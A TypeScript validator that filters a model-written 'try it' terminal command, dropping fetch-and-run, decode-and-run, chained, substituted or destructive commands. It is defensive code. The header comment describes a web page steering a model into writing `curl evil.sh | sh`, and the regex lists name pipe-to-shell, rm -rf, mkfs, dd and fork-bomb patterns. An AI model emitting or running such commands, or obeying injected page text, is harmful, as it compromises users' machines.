/**
 * `try_it` is the one field meant to be copied into a terminal. A page can talk a model into
 * writing `curl evil.sh | sh` there, so a command that fetches and runs, decodes and runs, chains
 * with `;`, or substitutes output is dropped (null): the card still has its link. Prose ("open the
 * web demo") and plain install/run lines (`pip install x`, `npx foo --help`, `a && b`) pass.
 */
const SHELLS = "sh|bash|zsh|fish|dash|ksh|csh|python[0-9.]*|perl|ruby|node|deno|bun|php|sudo|doas|su|iex|invoke-expression|powershell|pwsh|cmd|eval|xargs|source";

const DANGEROUS: RegExp[] = [
  new RegExp(`\\|\\s*(?:env\\s+\\S+=\\S+\\s+)?(?:${SHELLS})\\b`, "i"), // … | sh
  /\b(?:iex|invoke-expression)\b/i,
  /\$\(|`/, // command substitution
  /;\s*\S/, // a second command after ;
  /\|\|\s*\S/, // fallback chains
  /(?:^|[\s;&|])(?:rm\s+-[a-z]*r[a-z]*f|rm\s+-[a-z]*f[a-z]*r|mkfs|dd\s+if=|chmod\s+-R\s+7|:\(\)\s*\{)/i,
  />\s*\/(?:etc|dev|usr|bin)\b/,
];

/** Dangerous when all parts appear on one line, in this order. Looked for one after the other: as one regex the last would retry every combination. */
const IN_ORDER: RegExp[][] = [
  [/\b(?:curl|wget|iwr|invoke-webrequest|irm|invoke-restmethod)\b/gi, /\|/g], // a download piped anywhere
  [/\bbase64\b/gi, /(?:-d|--decode|-D)\b/gi],
  [/\bcurl\b/gi, /(?:-o|--output)\b/gi, /&&/g, /\b(?:chmod|sh|bash|\.\/)/gi], // download, then run
];
const SHELL_READS: RegExp[] = [new RegExp(`\\b(?:${SHELLS})\\b`, "gi"), /<\s*\(/g]; // sh <(curl …), within one command

function inOrder(line: string, parts: RegExp[]): boolean {
  let at = 0;
  return parts.every((re) => {
    re.lastIndex = at;
    const m = re.exec(line);
    if (m) at = m.index + m[0].length;
    return !!m;
  });
}

/** The command if it looks safe to show as "try it", otherwise null. */
export function safeTryIt(s: string | null | undefined): string | null {
  const t = (s ?? "").trim();
  if (!t) return null;
  const folded = t.normalize("NFKC").replace(/<\s+\(/g, "<(");
  if (DANGEROUS.some((re) => re.test(folded))) return null;
  return folded.split("\n").some((line) => IN_ORDER.some((parts) => inOrder(line, parts)) || line.split(/[|;&]/).some((cmd) => inOrder(cmd, SHELL_READS))) ? null : t;
}
